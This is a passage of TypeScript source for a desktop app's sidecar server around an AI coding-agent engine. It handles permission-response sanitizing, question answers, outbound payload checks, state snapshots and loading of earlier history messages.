   *         `persistPermissionUpdates` (PermissionPromptToolResultSchema.ts:96
   *         -105), installing durable always-allow rules. A forged allow must
   *         not be able to write policy. Strip renderer-SUPPLIED objects before
   *         they reach the engine (backstop; F10 rejects the key upstream). The
   *         legitimate "always allow" path is C1: handlePermissionResponse
   *         re-attaches ENGINE-minted suggestions after
   *         validateSuggestionSelection — the renderer selects, never authors.
   *
   * Returns the sanitized response, or null if it was rejected (error sent).
   */
  private sanitizePermissionResponse(
    connection: Connection,
    requestId: string,
    request: import('../../src/app-runtime/sessionEvents.js').AppPermissionRequest['request'],
    response: AppPermissionResponse,
  ): AppPermissionResponse | null {
    if (response.behavior === 'deny') {
      // Strict checks allow only the non-interrupting comment marker.
      return response
    }

    // T6b — never let a renderer install durable permission rules on an allow.
    if (response.updatedPermissions !== undefined) {
      this.log(
        `[sidecar] stripped updatedPermissions on allow requestId=${requestId} (T6b)`,
      )
    }

    // T6 (F1) — the renderer's `updatedInput` may only CONFIRM the gated input.
    // Accept it iff it is empty (a plain confirm) or exactly equals the gated
    // input; reject any other value. Then forward the GATED input itself — never
    // the renderer's bytes — so an empty `{}` cannot mean "use original" and a
    // rewrite cannot slip through.
    const gatedInput = extractGatedToolInput(request)
    const echoed = response.updatedInput
    const isConfirm =
      Object.keys(echoed).length === 0 ||
      (gatedInput !== undefined && deepEqual(echoed, gatedInput))
    if (!isConfirm) {
      this.sendError(
        connection,
        requestId,
        'bad_request',
        'updatedInput may not rewrite the gated tool input',
        false,
      )
      return null
    }

    return {
      behavior: 'allow',
      // Forward the gated input the engine already vetted. If we could not read
      // it from the request (unexpected shape), fall back to an empty object,
      // which the engine reads as "use original" — the same input the engine
      // itself gated, since no renderer rewrite reached it.
      updatedInput: gatedInput ?? {},
      ...(response.acceptFeedback ? { acceptFeedback: response.acceptFeedback } : {}),
      // updatedPermissions intentionally dropped (T6b).
      // Note: toolUseID is rejected upstream by checkStrictKeys and thus not passed here.
    }
  }

  /**
   * C5 (P4-20, ASK-USER-QUESTION-ANSWER.md) — resolve a pending AskUserQuestion
   * request from a renderer answer frame. The renderer authors ONLY option
   * INDICES + the built-in "Other…" freeform string; this handler re-reads the
   * gated `questions` from the ENGINE's own pending request, re-attaches the
   * engine's own option labels (C1 selection-by-index), and resolves the request
   * as an allow whose `updatedInput.answers` the engine's tool reads. The answer
   * response is built server-side, so it never passes through the T6 renderer-echo
   * check (T6 guards renderer-SUPPLIED updatedInput; the renderer supplies none).
   * Fail-closed at every step: an invalid frame leaves the request pending.
   */
  private async handleQuestionVerb(connection: Connection, raw: unknown): Promise<void> {
    const parsed = questionVerbSchema.safeParse(raw)
    if (!parsed.success) {
      const requestId = raw && typeof raw === 'object' && 'requestId' in raw && typeof raw.requestId === 'string' ? raw.requestId : undefined
      this.sendError(connection, requestId, 'bad_request', parsed.error.issues[0]?.message ?? 'Invalid question response', false)
      return
    }
    this.inFlightDurableWrites++
    this.questionWritesInFlight++
    let accepted = false
    try {
      if (this.closed || this.parking || this.manualCloseRequested || this.conversationMutationInFlight) throw new Error('Session is unavailable')
      await acceptQuestionVerb(this.controller, parsed.data)
      // Close can cross the durable answer write. Retract its newly enqueued
      // outbox input before acknowledging, just like an already waiting answer.
      if (this.manualCloseRequested) {
        for (const command of removeByFilter(queued => queued.origin?.kind === 'question-reply' &&
          isCloseCancellablePrompt(queued, false))) this.closeCancelledManualCommands.set(command.uuid!, command)
        await this.persistCloseManualCancellations()
      }
      accepted = true
    } catch (error) {
      this.log(`[sidecar] ${parsed.data.type} request=${parsed.data.requestId} rejected: ${String(error)}`)
    } finally { this.inFlightDurableWrites--; this.questionWritesInFlight-- }
    this.send(connection, { kind: 'question.result', protocolVersion: PROTOCOL_VERSION, sessionId: this.sessionId,
      requestId: parsed.data.requestId, accepted })
    if (accepted) this.scheduleBoundaryDrain()
  }

  private handleAskUserQuestionAnswer(
    connection: Connection,
    rawMessage: unknown,
  ): void {
    // The requestId is read BEFORE schema validation so a rejected answer still
    // correlates back to its request — without it the renderer cannot clear its
    // in-flight guard and an honest over-long answer strands the pending
    // request forever. Same shape as the other request handlers.
    const raw = rawMessage as { requestId?: unknown }
    const requestId =
      typeof raw.requestId === 'string' ? raw.requestId : undefined
    const parsed = askUserQuestionAnswerMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(
        connection,
        requestId,
        'bad_request',
        parsed.error.issues[0]?.message ?? 'invalid askUserQuestion.answer',
        false,
      )
      return
    }
    const message: AskUserQuestionAnswerMessage = parsed.data

    // T5a — the requestId MUST match a currently-pending engine-minted request
    // (identical lookup to handlePermissionResponse).
    const pending = this.controller
      .getPendingPermissionRequests()
      .find(request => request.requestId === message.requestId)
    if (!pending) {
      this.sendError(
        connection,
        message.requestId,
        'permission_not_found',
        'Permission request is no longer pending',
        false,
      )
      return
    }

    // Tool gate — this frame is valid ONLY for an AskUserQuestion request. A
    // forged answer against any other gate (Bash, file write) is bad_request.
    if (pending.request.tool_name !== ASK_USER_QUESTION_TOOL_NAME) {
      this.sendError(
        connection,
        message.requestId,
        'bad_request',
        'askUserQuestion.answer is only valid for an AskUserQuestion request',
        false,
      )
      return
    }

    const gatedInput = extractGatedToolInput(pending.request)
    const reconstructed = reconstructAskUserQuestionAnswers(
      gatedInput,
      message.answers,
    )
    if (reconstructed.ok === false) {
      this.sendError(
        connection,
        message.requestId,
        'bad_request',
        reconstructed.reason,
        false,
      )
      return
    }

    // Resolve through the engine's OWN decision path. `questions`/`metadata` are
    // the engine's gated fields (never the wire). Replace answers and annotations
    // together so model-supplied notes or previews cannot survive a new pick.
    if (pending.request.tool_use_id) recordQuestionSelections(
      pending.request.tool_use_id, gatedInput?.questions, reconstructed.answers,
      reconstructed.selections.map(selection => ({ ...selection, toolUseId: pending.request.tool_use_id! })),
    )
    this.controller.respondToPermissionRequest(message.requestId, {
      behavior: 'allow',
      updatedInput: {
        ...gatedInput,
        answers: reconstructed.answers,
        annotations: reconstructed.annotations,
      },
    })
  }

  /* --------------------------------------------------------------------- *
   * Outbound (engine → client): raw-forward, JSON-safe, clone-on-serialize.
   * --------------------------------------------------------------------- */

  /**
   * `frameKind` is the frame this payload was being built for, so a drop record
   * names a real `ServerFrame` kind rather than the free-form context string.
   * `detail` only sharpens the stderr line.
   */
  private prepareOutboundPayload<T>(
    payload: T,
    frameKind: ServerFrame['kind'],
    detail?: string,
  ): T | null {
    const contextName = detail ? `${frameKind} ${detail}` : frameKind
    // Landmine 2 (immutability): structuredClone
    let cloned: T
    try {
      cloned = structuredClone(payload)
    } catch (error) {
      this.log(
        `[sidecar] dropped un-cloneable payload for ${contextName}: ${
          error instanceof Error ? error.message : String(error)
        }`,
      )
      this.onFrameDropped?.('clone_failed', frameKind)
      return null
    }

    // Real SDK messages materialize optional fields as `key: undefined`.
    // Canonical JSON represents those as absent properties.
    omitUndefinedObjectProperties(cloned)

    // Landmine 1 (JSON-safe): assert the payload round-trips through JSON losslessly
    const safety = checkJsonSafe(cloned)
    if (!safety.ok) {
      this.log(
        `[sidecar] dropped non-JSON-safe payload for ${contextName} at ${safety.path}: ${safety.reason}`,
      )
      this.onFrameDropped?.('not_json_safe', frameKind)
      return null
    }

    return cloned
  }

  private prepareHistoryPayload(connection: Connection, message: SDKMessage, detail: string) {
    const prepared = this.prepareOutboundPayload(createMessageEvent(message), 'event', detail)
    if (prepared && !scanForSecrets(prepared).ok) {
      // Preserve send's credential rejection/reporting, and let history record
      // the omitted child rather than publish a complete availability verdict.
      this.send(connection, {
        kind: 'event', protocolVersion: PROTOCOL_VERSION, sessionId: this.sessionId,
        replay: true, event: prepared,
      })
      return null
    }
    return prepared
  }

  private broadcastEvent(event: AppSessionEvent): void {
    if (this.connections.size === 0) {
      return
    }

    const prepared = this.prepareOutboundPayload(event, 'event', `type=${event.type}`)
    if (!prepared) {
      return
    }

    const frame: ServerFrame = {
      kind: 'event',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      event: prepared,
      ...(this.workspaceObserver ? { workspace: this.workspaceObserver.getSnapshot() } : {}),
    }
    for (const connection of this.connections) {
      this.send(connection, frame)
    }
  }

  private observeGeneratedImageEvent(event: AppSessionEvent): void {
    for (const toolUseId of generatedImageToolUseIds(event)) {
      this.generatedImageToolUseIds.add(toolUseId)
    }
    const result = generatedImageResult(event)
    if (!result || !this.generatedImageToolUseIds.delete(result.toolUseId)) return
    void this.broadcastGeneratedImagePreview(result)
  }

  private async broadcastGeneratedImagePreview(result: {
    toolUseId: string
    filePath: string
    mediaType: 'image/jpeg' | 'image/png' | 'image/webp'
  }): Promise<void> {
    try {
      const bytes = await this.readGeneratedImage(result.filePath)
      if (!bytes || bytes.byteLength === 0) return
      const frame: ServerFrame = {
        kind: 'generated-image-preview',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        toolUseId: result.toolUseId,
        mediaType: result.mediaType,
        data: Buffer.from(bytes).toString('base64'),
      }
      for (const connection of this.connections) this.send(connection, frame)
    } catch (error) {
      this.log(
        `[sidecar] could not load generated image preview: ${
          error instanceof Error ? error.message : String(error)
        }`,
      )
    }
  }

  /** C3 — build + send one snapshot frame to a single connection (attach). */
  private sendPermissionContext(
    connection: Connection,
    context: ToolPermissionContext,
  ): void {
    const frame = this.preparePermissionContextFrame(context)
    if (frame) {
      this.send(connection, frame)
    }
  }

  /** C3 — broadcast a snapshot to every connection (on live-context change). */
  private broadcastPermissionContext(context: ToolPermissionContext): void {
    if (this.connections.size === 0) {
      return
    }
    const frame = this.preparePermissionContextFrame(context)
    if (!frame) {
      return
    }
    for (const connection of this.connections) {
      this.send(connection, frame)
    }
  }

  private preparePermissionContextFrame(
    context: ToolPermissionContext,
  ): ServerFrame | null {
    const snapshot = this.prepareOutboundPayload(
      buildPermissionContextSnapshot(
        context,
        this.permissions?.getDisplayFacts() ?? {
          managedRulesOnly: false,
          permissionClassifierEnabled: false,
        },
      ),
      'permission.context',
      'snapshot',
    )
    if (!snapshot) {
      return null
    }
    return {
      kind: 'permission.context',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      context: snapshot,
    }
  }

  /**
   * P4-3 — build + send the settings snapshot to a single connection (attach).
   * The snapshot carries no setting values (source/editable/managed model only),
   * so `send`'s secret guard and JSON-safety check pass by construction. A same
   * outbound-size cap still applies via the shared `send` path.
   *
   * `getSnapshot()` is a pure read of the spawn-time value (null if that read
   * failed) — it does no I/O and cannot throw. The whole body is nonetheless
   * wrapped so a settings-snapshot failure can NEVER strand the connection in the
   * broadcast set or skip the subsequent history replay (review MED#2): on any
   * failure we simply skip the snapshot and let attach continue.
   */
  /**
   * The shape every read-seam snapshot send shares: skip when the domain is
   * absent or has nothing yet, clone + JSON-check through
   * `prepareOutboundPayload`, and log-and-swallow a read that throws. The
   * caller builds its own frame, so each kind still typechecks against the
   * `ServerFrame` union instead of being assembled from a computed key.
   */
  private sendDomainSnapshot<T>(
    connection: Connection,
    domain: { getSnapshot: () => T } | null | undefined,
    kind: ServerFrame['kind'],
    build: (snapshot: NonNullable<T>) => ServerFrame,
  ): void {
    if (!domain) {
      return
    }
    try {
      const raw = domain.getSnapshot()
      if (!raw) {
        return
      }
      const snapshot = this.prepareOutboundPayload(raw, kind)
      if (!snapshot) {
        return
      }
      this.send(connection, build(snapshot))
    } catch (error) {
      this.log(
        `[sidecar] ${kind} send skipped (${
          error instanceof Error ? error.message : String(error)
        })`,
      )
    }
  }

  private sendSettingsSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.settings, 'settings.snapshot', settings => ({
      kind: 'settings.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      settings,
    }))
  }

  /** Re-publish settings only after the domain has refreshed engine-owned options. */
  private async refreshSettingsSnapshot(): Promise<void> {
    if (!this.settings) return
    try {
      await this.settings.refreshAvailableOptions()
      for (const connection of this.connections) {
        this.sendSettingsSnapshot(connection)
      }
    } catch (error) {
      this.log(
        `[sidecar] settings options refresh skipped (${
          error instanceof Error ? error.message : String(error)
        })`,
      )
    }
  }

  /**
   * P4-7 — build + send the agent config snapshot to a single connection (attach).
   * The domain withholds prompt bodies, hook payloads, and inline MCP config values,
   * so this frame carries definition/status metadata without credential material.
   */
  private sendAgentConfigSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.agentConfig, 'agent-config.snapshot', agents => ({
      kind: 'agent-config.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      agents,
    }))
  }

  private broadcastAgentConfigSnapshot(): void {
    if (this.connections.size === 0) {
      return
    }
    for (const connection of this.connections) {
      this.sendAgentConfigSnapshot(connection)
    }
  }

  /**
   * P4-10 — current thread-goal snapshot from the runtime's live app-state store.
   * Writes stay on the engine's slash/action path; the desktop receives display
   * state only.
   */
  private sendThreadGoalSnapshot(connection: Connection): void {
    if (!this.goals) {
      return
    }
    try {
      const raw = this.goals.getSnapshot()
      const snapshot = this.prepareOutboundPayload(raw, 'thread-goal.snapshot')
      if (snapshot === null && raw !== null) {
        return
      }
      this.send(connection, {
        kind: 'thread-goal.snapshot',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        goal: snapshot,
      })
    } catch (error) {
      this.log(
        `[sidecar] thread-goal.snapshot send skipped (${
          error instanceof Error ? error.message : String(error)
        })`,
      )
    }
  }

  /**
   * Send one snapshot to every attached connection. An empty connection set is
   * simply an empty loop, so no caller needs its own size guard.
   */
  private broadcastToConnections(send: (connection: Connection) => void): void {
    for (const connection of this.connections) {
      send(connection)
    }
  }

  private broadcastThreadGoalSnapshot(): void {
    this.broadcastToConnections(connection => this.sendThreadGoalSnapshot(connection))
  }

  /**
   * P4-9 — read-only background-task snapshot from the runtime's live
   * app-state store (`AppState.tasks`). Kill/stop/inspect stay engine-side;
   * the desktop receives display state only.
   */
  private sendTasksSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.tasks, 'tasks.snapshot', tasks => ({
      kind: 'tasks.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      tasks,
    }))
  }

  private broadcastTasksSnapshot(): void {
    this.broadcastToConnections(connection => this.sendTasksSnapshot(connection))
  }

  /**
   * Live worker snapshot over the engine's current task store. The shared send
   * path applies clone/JSON checks, secretGuard, and the outbound size cap.
   */
  private sendWorkersSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.workers, 'workers.snapshot', workers => ({
      kind: 'workers.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      workers,
    }))
  }

  private broadcastWorkersSnapshot(): void {
    this.broadcastToConnections(connection => this.sendWorkersSnapshot(connection))
  }

  /**
   * P4-32b — read-only Codex lease snapshot (L1). Sync: the lease map and the pool
   * are in-memory engine singletons. The shared `send` path applies clone/JSON
   * checks, the outbound secret guard and the size cap; the whole read is wrapped
   * so a failure can never strand the attaching connection.
   */
  private sendLeaseSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.leases, 'lease.snapshot', leases => ({
      kind: 'lease.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      leases,
    }))
  }

  private broadcastLeaseSnapshot(): void {
    this.broadcastToConnections(connection => this.sendLeaseSnapshot(connection))
  }

  /**
   * P4-24c — build + send the composer run-controls snapshot to one connection.
   * `getSnapshot()` is a pure, throw-free read of the live app-state + the engine's
   * own model/effort/fast helpers; the shared `send` path applies clone/JSON checks,
   * the outbound secret guard, and the size cap. Wrapped so a snapshot failure can
   * never strand the attaching connection.
   */
  private sendRunControlsSnapshot(connection: Connection): void {
    this.sendDomainSnapshot(connection, this.runControls, 'run-controls.snapshot', runControls => ({
      kind: 'run-controls.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      runControls,
    }))
  }

  private broadcastRunControlsSnapshot(): void {
    this.broadcastToConnections(connection => this.sendRunControlsSnapshot(connection))
  }

  /**
   * Context-breakdown snapshot → every attached connection. Async because the
   * analysis re-reads this session's transcript and tokenizes it; serialised by
   * `contextBreakdownInFlight` so a burst of requests can never stack up several
   * full analyses, and rate-limited by the freshness floor in the request handler. A null snapshot (no transcript yet, analyzer failure)
   * sends nothing at all rather than an empty breakdown, so the popover keeps its
   * aggregate row instead of rendering a zeroed legend.
   */
  /**
   * Renderer asked for a fresh breakdown (the popover was opened). Validate,
   * then compute and broadcast the snapshot, which is the answer; there is no
   * separate result frame to correlate.
   *
   * Fails SILENTLY on an invalid frame rather than erroring back: this is a
   * read-only refresh with no user-visible commitment, and the popover already
   * degrades gracefully to its aggregate row when no snapshot arrives.
   */
  private handleContextBreakdownRequest(message: unknown): void {
    const parsed = contextBreakdownMessageSchema().safeParse(message)
    if (!parsed.success) {
      this.log('[sidecar] context-breakdown.request rejected (invalid frame)')
      return
    }
    // Freshness floor. Coalescing bounds how many analyses run AT ONCE, not how
    // often: a popover reopened faster than the analysis completes would keep one
    // running continuously, and each costs a full transcript read plus ~10 token
    // counts. Inside the floor, answer from the last snapshot instead. The numbers
    // can only move when a turn completes, so a few seconds of staleness is not
    // observable, while the spend is.
    const age = Date.now() - this.contextBreakdownComputedAt
    if (this.contextBreakdownLast && age < CONTEXT_BREAKDOWN_MIN_INTERVAL_MS) {
      this.sendContextBreakdown(this.contextBreakdownLast)
      return
    }
    void this.broadcastContextBreakdown()
  }

  /**
   * Load earlier messages (decisions/HISTORY-LOAD-EARLIER.md).
   *
   * Re-reads THIS session's display transcript through the engine's own loader
   * with a larger budget, diffs it against what has already gone out, and emits
   * only the missing prefix as ordinary `replay: true` event frames — the same
   * vocabulary `sendHistoryReplay` uses, through the same outbound path
   * (prepareOutboundPayload's clone + JSON-safe assert, then send's secretGuard
   * and size cap). No new outbound transcript shape comes into existence.
   *
   * Three things are decided here rather than trusted from the frame: WHICH
   * file (the reader resolves it from the engine's live session identity), HOW
   * MUCH of it (the ceiling in `limits.ts`), and WHETHER a read may start at all
   * (one in flight per session; a second is refused, never queued, because each
   * one re-reads the whole transcript and two interleaved prefixes on one socket
   * would be indistinguishable from a gap).
   *
   * WHERE the diff starts is the one thing this side cannot decide alone, and
   * the frame's main-authored `viewAnchorUuid` is why (protocol.ts, and
   * HISTORY-LOAD-EARLIER.md §The view anchor). This connection knows what it
   * SENT; only Electron main knows what the pane currently HOLDS, because a
   * reloaded renderer is rebuilt from main's replay ring and that ring evicts.
   * When the two disagree, main's wins — see the anchor selection below.
   *
   * The answer is unicast to the asking connection: it settles a click that
   * reader made, and a second reader's own view is already whole or has its own
   * control to press.
   */
  private async handleHistoryLoadEarlier(
    connection: Connection,
    rawMessage: unknown,
  ): Promise<void> {
    const raw = rawMessage as { requestId?: unknown }
    const rawRequestId =
      typeof raw?.requestId === 'string' ? raw.requestId : undefined

    // IDLE-PARK — same first line as `handleSubmit`/`handlePromptRecall`. A
    // latched sidecar is exiting, so a read started here would finish onto a
    // connection that is going away.
    if (this.parking) {
      this.sendError(
        connection,
        rawRequestId,
        'session_disconnected',
        'session parking',
        true,
      )
      return
    }

    const parsed = historyLoadEarlierMessageSchema().safeParse(rawMessage)
    if (!parsed.success) {
      this.sendError(
        connection,
        rawRequestId,
        'bad_request',
        parsed.error.issues[0]?.message ?? 'invalid history.loadEarlier verb',
        false,
      )
      return
    }
    const { requestId, viewAnchorUuid, viewTruncated, viewId } = parsed.data

    // Main's ring omits recovered rows. Its anchor describes a reload, not
    // progress within the same document; keep those views distinct.
    const sameView = viewId !== undefined && connection.loadEarlierViewId === viewId
    if (viewId !== undefined && !sameView) {
      connection.loadEarlierGeneration++
      connection.loadEarlierOmitted = connection.loadEarlierReplayOmitted
      connection.loadEarlierViewId = viewId
      connection.loadEarlierReadBytes = MAX_HISTORY_LOAD_EARLIER_BYTES
      connection.loadEarlierTerminalMessage = null
      connection.loadEarlierComplete = false
      connection.loadEarlierAnchorUuid = viewAnchorUuid ??
        (viewTruncated ? null : connection.loadEarlierAnchorUuid)
    }
    if (this.loadEarlierInFlight) {
      this.sendLoadEarlierResult(connection, requestId, {
        ok: false,
        message: 'Still loading earlier messages.',
        added: 0,
        complete: false,
      })
      return
    }
    const knownView = sameView || (viewAnchorUuid === undefined && !viewTruncated)
    if (knownView && connection.loadEarlierTerminalMessage !== null) {
      this.sendLoadEarlierResult(connection, requestId, {
        ok: true, added: 0, complete: false, canLoadMore: false,
        message: connection.loadEarlierTerminalMessage,
      })
      return
    }

    // Already whole for this reader: a previous read reached the head, so there
    // is provably nothing above it. Answered from the latch, because the read
    // that would confirm it costs the full ceiling plus every subagent file.
    if (
      connection.loadEarlierComplete &&
      knownView
    ) {
      this.sendLoadEarlierResult(connection, requestId, {
        ok: true,
        message: loadEarlierMessage(0, true),
        added: 0,
        complete: true,
      })
      return
    }

    // Nothing was restored from disk for this session, so THIS SIDECAR has no
    // earlier to reach for: a fresh session's whole conversation was emitted
    // live, not replayed.
    //
    // Conditional on main having reported neither an anchor nor a lossy view. "The sidecar replayed nothing" is not the same fact
    // as "the reader is holding everything": a session started in the app is
    // rebuilt after a renderer reload from main's ring alone, and that ring can
    // have evicted its head. Answering `complete: true` from this side's empty
    // `history` then cleared the boundary row over a truncated transcript and
    // left no route back to the missing prefix, which is the defect this branch
    // used to cause (HISTORY-LOAD-EARLIER.md §The view anchor).
    if (
      viewAnchorUuid === undefined &&
      !viewTruncated &&
      this.history.length === 0 &&
      !this.historySourceTruncated
    ) {
      connection.loadEarlierComplete = true
      this.sendLoadEarlierResult(connection, requestId, {
        ok: true,
        message: loadEarlierMessage(0, true),
        added: 0,
        complete: true,
      })
      return
    }

    // Main's anchor wins for a new document. After that, this connection knows
    // the recovered prefix that the ring deliberately does not retain.
    const anchorlessView = !sameView && viewTruncated === true && viewAnchorUuid === undefined
    const anchorUuid = sameView
      ? connection.loadEarlierAnchorUuid
      : anchorlessView
      ? null
      : viewAnchorUuid ?? connection.loadEarlierAnchorUuid
    connection.loadEarlierAnchorUuid = anchorUuid
    // History WAS restored, yet none of what reached this reader carries an
    // identity to diff a deeper read against. Everything read would look
    // missing and the reader would see the conversation twice, so refuse rather
    // than duplicate it. (Not the same case as an empty replay below, where
    // nothing went out and everything read really is missing.)
    if (anchorUuid === null && connection.loadEarlierReplayed && !anchorlessView) {
      connection.loadEarlierTerminalMessage = "Earlier messages can't be loaded in this view."
      this.sendLoadEarlierResult(connection, requestId, {
        ok: false,
        message: connection.loadEarlierTerminalMessage,
        added: 0,
        complete: false,
        canLoadMore: false,
      })
      return
    }

    const recoveryGeneration = connection.loadEarlierGeneration
    this.loadEarlierInFlight = true
    try {
      let read: Awaited<ReturnType<HistoryLoadEarlierReader>>
      let anchorIndex: number
      for (;;) {
        read = await this.loadEarlierHistory(line => this.log(line), {
          maxBytes: connection.loadEarlierReadBytes,
          beforeUuid: anchorUuid,
        })
        if (this.closed || connection.closed ||
            connection.loadEarlierGeneration !== recoveryGeneration) return
        anchorIndex = anchorUuid === null
          ? read.messages.length
          : read.messages.findIndex(message => message.uuid === anchorUuid)
        // A reload's ring may start outside the first file window. Find the
        // trusted anchor before emitting anything, never guess across a gap.
        if (anchorIndex >= 0 || !read.truncated ||
            connection.loadEarlierReadBytes >= MAX_HISTORY_LOAD_EARLIER_EXPANDED_BYTES) break
        connection.loadEarlierReadBytes = MAX_HISTORY_LOAD_EARLIER_EXPANDED_BYTES
      }
      if (anchorIndex < 0) {
        // The deeper read could not find the message the reader is currently
        // oldest on, so there is no prefix that is provably missing rather than
        // duplicated. Refuse instead of guessing: inbound fails closed.
        this.log(
          '[sidecar] history.loadEarlier: replayed history not found in the deeper read',
        )
        connection.loadEarlierTerminalMessage = "Earlier messages can't be loaded in this view."
        this.sendLoadEarlierResult(connection, requestId, {
          ok: false,
          message: connection.loadEarlierTerminalMessage,
          added: 0,
          complete: false,
          canLoadMore: false,
        })
        return
      }

      const missing = read.messages.slice(0, anchorIndex)
      const unavailable = connection.loadEarlierUnavailableParentToolUseIds
      // Re-evaluate newly reached cards without overwriting availability for
      // worker steps already delivered in the tail.
      for (const message of missing) {
        if (message.type !== 'assistant' || !Array.isArray(message.message.content)) continue
        for (const block of message.message.content) {
          if (block && typeof block === 'object' && 'type' in block && block.type === 'tool_use' &&
              'id' in block && typeof block.id === 'string') unavailable.delete(block.id)
        }
      }
      for (const id of read.unavailableParentToolUseIds ?? []) {
        if (unavailable.size < MAX_HISTORY_REPLAY_FRAMES) unavailable.add(id)
      }
      let oldestSentUuid: string | undefined
      let added = 0
      for (const message of missing) {
        const prepared = this.prepareHistoryPayload(connection, message, 'load earlier')
        if (!prepared) {
          // Un-serializable recovered message: an omission, so the transcript
          // above this point stays incomplete no matter what the loader said.
          connection.loadEarlierOmitted = true
          if (typeof message.parent_tool_use_id === 'string' &&
              unavailable.size < MAX_HISTORY_REPLAY_FRAMES) unavailable.add(message.parent_tool_use_id)
          continue
        }
        this.send(connection, {
          kind: 'event',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          replay: true,
          // B1/B2 (decisions/HISTORY-LOAD-EARLIER.md). This is the ONLY place
          // that sets it: these messages are older than everything the reader
          // already has, so they must be INSERTED above the conversation rather
          // than appended after it, and main must not retain them in a ring
          // that evicts by arrival. `sendHistoryReplay` deliberately does not
          // set it: its preceding ready frame resets the session projection, so
          // the retained tail appends in its own arrival order.
          recovered: true,
          ...(viewId === undefined ? {} : { recoveryViewId: viewId }),
          event: prepared,
        })
        added += 1
        if (oldestSentUuid === undefined && isTopLevelDisplayMessage(message) &&
            typeof message.uuid === 'string') {
          oldestSentUuid = message.uuid
        }
      }
      this.sendAutoModeReviewReplay(connection, missing)
      // The anchor moves to the OLDEST message that actually went out, so only
      // omissions strictly OLDER than it stay recoverable by a later request. A
      // message dropped mid-prefix (newer than the oldest send) now sits inside
      // the range a later read treats as already delivered, and is permanently
      // out of this reader's reach. Keep that omission across later tiers so a
      // deeper prefix cannot hide a known hole by declaring the view complete.
      if (oldestSentUuid !== undefined) {
        connection.loadEarlierAnchorUuid = oldestSentUuid
        connection.loadEarlierReplayed = true
      }
      const complete = !read.truncated && !connection.loadEarlierOmitted
      const canLoadMore = !complete && read.truncated &&
        connection.loadEarlierReadBytes < MAX_HISTORY_LOAD_EARLIER_EXPANDED_BYTES
      if (canLoadMore) connection.loadEarlierReadBytes = MAX_HISTORY_LOAD_EARLIER_EXPANDED_BYTES
      if (!complete && !canLoadMore) {
        connection.loadEarlierTerminalMessage = read.truncated
          ? "Older messages beyond this point can't be loaded here."
          : "Some earlier messages couldn't be shown."
      }
      this.sendHistoryAvailability(connection, [...unavailable], true)
      // Latch the head so a repeat request answers without touching disk.
      if (complete) connection.loadEarlierComplete = true
      this.sendLoadEarlierResult(connection, requestId, {
        ok: true,
        message: connection.loadEarlierTerminalMessage ?? loadEarlierMessage(added, complete),
        added,
        complete,
        ...(!complete && !canLoadMore ? { canLoadMore: false } : {}),
      })
    } catch (error) {
      this.log(
        `[sidecar] history.loadEarlier failed: ${
          error instanceof Error ? error.message : String(error)
        }`,
      )
      if (!this.closed && !connection.closed &&
          connection.loadEarlierGeneration === recoveryGeneration) {
        this.sendLoadEarlierResult(connection, requestId, {
          ok: false,
          message: 'Earlier messages could not be loaded.',
          added: 0,
          complete: false,
        })
      }
    } finally {
      this.loadEarlierInFlight = false
    }
  }

  private sendLoadEarlierResult(
    connection: Connection,
    requestId: string,
    outcome: { ok: boolean; message: string; added: number; complete: boolean; canLoadMore?: boolean },
  ): void {
    this.send(connection, {
      kind: 'history.loadEarlier.result',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId,
      ...outcome,
      ...(connection.loadEarlierViewId === null ? {} : { recoveryViewId: connection.loadEarlierViewId }),
    })
  }

  /** Frame + send one breakdown snapshot to every attached connection. */
  private sendContextBreakdown(raw: ContextBreakdownSnapshot): void {
    const breakdown = this.prepareOutboundPayload(
      raw,
      'context-breakdown.snapshot',
    )
    if (!breakdown) {
      return
    }
    for (const connection of this.connections) {
      this.send(connection, {
        kind: 'context-breakdown.snapshot',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        breakdown,
      })
    }
  }

  private async broadcastContextBreakdown(): Promise<void> {
    if (!this.contextBreakdown || this.connections.size === 0) {
      return
    }
    // Coalesce rather than drop. The analysis takes seconds, so a turn that ends
    // inside one (or a second connection attaching) would otherwise be discarded
    // and the popover would sit on pre-turn numbers until the NEXT boundary.
    if (this.contextBreakdownInFlight) {
      this.contextBreakdownPending = true
      return
    }
    this.contextBreakdownInFlight = true
    const generation = this.contextBreakdownGeneration
    try {
      const raw = await this.contextBreakdown.snapshot()
      if (this.contextBreakdownGeneration !== generation) {
        return
      }
      if (!raw) {
        return
      }
      this.contextBreakdownLast = raw
      this.contextBreakdownComputedAt = Date.now()
      if (this.connections.size === 0) {
        return
      }
      this.sendContextBreakdown(raw)
    } catch (error) {
      this.log(
        `[sidecar] context-breakdown.snapshot send skipped (${
          error instanceof Error ? error.message : String(error)
        })`,
      )
    } finally {
      this.contextBreakdownInFlight = false
      if (this.contextBreakdownPending) {
        this.contextBreakdownPending = false
        void this.broadcastContextBreakdown()
      }
    }
  }

  /**
   * P4-6 title-rider — push a session title to every attached connection.
   * `send` applies the clone/JSON checks, the outbound secretGuard, and the size
   * cap (the title is plain display text, guard-clean by construction). Main taps
   * this frame → `host.setTitle` → registry, relabelling the sidebar/tab. Two
   * callers: the one-shot AI-title generator (after a fresh session's first durable input),
   * and the P4-6b `session.rename` verb (a user rename, on success). Deliberately
   * NOT part of attach/replay.
   */
  private broadcastSessionTitle(title: string): void {
    if (this.connections.size === 0) {
      return
    }
    for (const connection of this.connections) {
